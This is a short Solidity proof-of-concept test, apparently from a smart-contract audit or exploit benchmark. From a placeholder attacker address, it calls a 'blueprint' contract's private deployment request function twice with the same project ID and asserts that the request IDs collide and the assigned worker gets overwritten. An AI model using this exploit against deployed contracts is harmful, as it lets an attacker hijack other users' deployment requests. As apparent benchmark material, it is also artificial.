// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        bytes32 P = keccak256("proj-l08");
        string memory prop = "proposal";
        string memory url = "http://x";
        address w1 = address(0x1111);
        address w2 = address(0x2222);

        vm.prank(attacker);
        bytes32 rid1 = blueprint.createProjectIDAndPrivateDeploymentRequest(P, prop, w1, url);

        vm.prank(attacker);
        try blueprint.createProjectIDAndPrivateDeploymentRequest(P, prop, w2, url) returns (bytes32 rid2) {
            assertEq(rid1, rid2, "requestIDs should collide");
            (, address w) = blueprint.requestDeploymentStatus(rid1);
            assertEq(w, w2, "worker should be overwritten");
        } catch {
            assertTrue(false, "second call reverted: no collision/overwrite");
        }
    }
}
